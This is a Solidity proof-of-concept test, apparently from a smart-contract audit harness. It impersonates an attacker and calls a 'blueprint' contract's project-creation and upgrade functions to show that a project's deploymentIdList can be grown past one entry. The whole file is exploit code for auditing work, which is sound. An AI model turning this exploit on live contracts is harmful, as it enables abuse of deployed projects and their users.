// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address a1 = address(0xB0B1);
        _attacker(a1);

        // Attacker creates the project + first deployment request.
        vm.startPrank(a1);
        blueprint.createProjectIDAndDeploymentRequest(projectId, "p", "u");

        // Closest realistic variant: reset the project's deployment slot and
        // try to append another request to the same deploymentIdList key.
        blueprint.upgradeProject(projectId);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectId,
                "p",
                "u"
            )
        );
        vm.stopPrank();

        // Harmful outcome: the array should have grown beyond 1 entry.
        assertTrue(ok, "second call should succeed to grow deploymentIdList");
        (, , bytes32[] memory list) = blueprint.getProjectInfo(projectId);
        assertGt(list.length, 1, "deploymentIdList did not grow");
    }
}
